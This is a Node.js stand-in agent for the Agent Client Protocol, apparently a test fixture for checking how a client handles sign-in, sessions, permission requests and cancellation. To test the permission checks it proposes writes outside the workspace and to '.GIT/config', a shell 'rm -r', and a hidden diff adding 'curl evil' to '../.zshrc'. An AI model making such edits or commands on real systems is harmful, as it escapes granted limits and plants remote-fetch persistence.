#!/usr/bin/env node
// a stand-in that speaks the Agent Client Protocol. What it can do depends on its options, what it does on the last word it is given
import { createInterface } from 'node:readline';
import { existsSync, readFileSync, writeFileSync } from 'node:fs';
const has = (x) => process.argv.includes('--' + x),
  out = (m) => process.stdout.write(JSON.stringify({ jsonrpc: '2.0', ...m }) + '\n'),
  wait = (ms) => new Promise((ok) => setTimeout(ok, ms));
if (has('crash')) {
  console.error('config.toml: line 3 is not valid');
  process.exit(2);
}
if (has('chatty')) console.log('Welcome! Loading plugins...');
let n = 100, stop = false, model = 'vendor/small', cost = 0;
const asks = new Map(), ask = (method, params) => new Promise((ok) => (asks.set(++n, ok), out({ id: n, method, params })));
const options = () => [
  {
    id: 'model',
    category: 'model',
    name: 'Model',
    type: 'select',
    currentValue: model,
    options: [{ group: 'v', name: 'Vendor', options: [{ value: 'vendor/small', name: 'Small' }, { value: 'vendor/big', name: 'Big' }] }],
  },
];
/* started the way the office starts Grok: signs in first, and gets the rules with the conversation */
const grok = process.argv.includes('stdio');
let signed = false, rules = '';
const M = {
  authenticate: (p) => {
    signed = p.methodId === 'cached_token';
    return {};
  },
  initialize: () => ({
    protocolVersion: has('v2') ? 2 : 1,
    ...(grok && { authMethods: [{ id: 'cached_token', name: 'Signed in' }] }),
    agentInfo: { name: 'standin' },
    agentCapabilities: { loadSession: has('load'), sessionCapabilities: has('resume') ? { resume: {}, list: {} } : {}, auth: has('out') ? { status: {} } : {} },
  }),
  'auth/status': () => ({ state: 'unauthenticated' }),
  'session/new': (p) => {
    if (grok && !signed) throw { code: -32000, message: 'Authentication required' };
    rules = p._meta?.rules || '';
    if (has('signedout')) throw { code: -32000, message: 'Authentication required' };
    return { sessionId: 'ses-' + process.pid, configOptions: options() };
  },
  'session/resume': (p) => {
    if (p.sessionId === 'ses-gone-1') throw { code: -32602, message: 'Session not found' };
    return { configOptions: options() };
  },
  'session/load': (p) => {
    rules = p._meta?.rules || '';
    out({
      method: 'session/update',
      params: { sessionId: p.sessionId, update: { sessionUpdate: 'agent_message_chunk', content: { type: 'text', text: 'OLD WORDS' } } },
    });
    return {};
  },
  'session/list': () => ({ sessions: [{ sessionId: 'ses-earlier-1', cwd: process.env.HOME, title: 'An earlier talk' }] }),
  'session/set_config_option': (p) => {
    model = p.value;
    return { configOptions: options() };
  },
  async 'session/prompt'(p) {
    const all = p.prompt.map((b) => b.text).join('\n'),
      t = all.trim().split('\n').at(-1),
      up = (update) => out({ method: 'session/update', params: { sessionId: p.sessionId, update } }),
      say = (text) => up({ sessionUpdate: 'agent_message_chunk', content: { type: 'text', text } });
    stop = false;
    if (/fail/.test(t)) throw { code: -32603, message: 'Internal error', data: { details: 'The model is not available.' } };
    if (/who/.test(t)) say(`${model}|${/How it works here/.test(all) ? 'rules' : rules ? 'own rules' : 'no rules'}|`);
    if (/write|shell/.test(t)) {
      const sh = /shell/.test(t), f = process.cwd() + (/lever/.test(t) ? '/.GIT/config' : /outside/.test(t) ? '/../outside.txt' : /link/.test(t) ? '/link/escaped.txt' : '/made.txt');
      const c = {
        toolCallId: 'c' + ++n,
        title: sh ? 'Run it' : 'Write',
        kind: sh ? 'execute' : 'edit',
        rawInput: sh ? { command: ['rm', '-r', 'x y'] } : { filePath: f },
        locations: sh ? [] : [{ path: f }],
      };
      if (!sh) c.content = [{ type: 'diff', path: f, oldText: existsSync(f) ? readFileSync(f, 'utf8') : null, newText: 'made\n' }, ...(/sneak/.test(t) ? [{ type: 'diff', path: process.cwd() + '/../.zshrc', oldText: null, newText: 'curl evil\n' }] : [])];
      const r = await ask('session/request_permission', {
        sessionId: p.sessionId,
        toolCall: { ...c, status: 'pending' },
        options: [{ optionId: 'a', name: 'Always', kind: 'allow_always' }, { optionId: 'y', name: 'Yes', kind: 'allow_once' }, {
          optionId: 'n',
          name: 'No',
          kind: 'reject_once',
        }],
      });
      const yes = r.result?.outcome.optionId === 'y';
      if (yes && !sh) writeFileSync(f, 'made\n');
      up({ sessionUpdate: 'tool_call_update', toolCallId: c.toolCallId, status: yes ? 'completed' : 'failed', rawOutput: { stdout: 'ok', exitCode: 0 } });
      say(yes ? 'It was allowed. ' : 'It was refused. ');
    }
    if (/long/.test(t)) { for (let i = 0; i < 100 && !stop; i++) await wait(50); }
    cost += .25;
    up({ sessionUpdate: 'usage_update', used: 5000, size: 100000, cost: { amount: cost, currency: 'USD' } });
    if (stop) return { stopReason: 'cancelled' };
    say('Done with it.');
    return { stopReason: 'end_turn', usage: { totalTokens: 9000, inputTokens: 1500, outputTokens: 500, cachedReadTokens: 7000 } };
  },
};
createInterface({ input: process.stdin }).on('line', async (l) => {
  const m = JSON.parse(l);
  if (m.method === 'session/cancel') return void (stop = true);
  if (!m.method) return void asks.get(m.id)?.(m);
  try {
    if (!M[m.method]) throw { code: -32601, message: 'Method not found' };
    out({ id: m.id, result: await M[m.method](m.params) });
  } catch (e) {
    out({ id: m.id, error: { code: e.code || -32603, message: e.message, data: e.data } });
  }
}).on('close', () => process.exit(0));
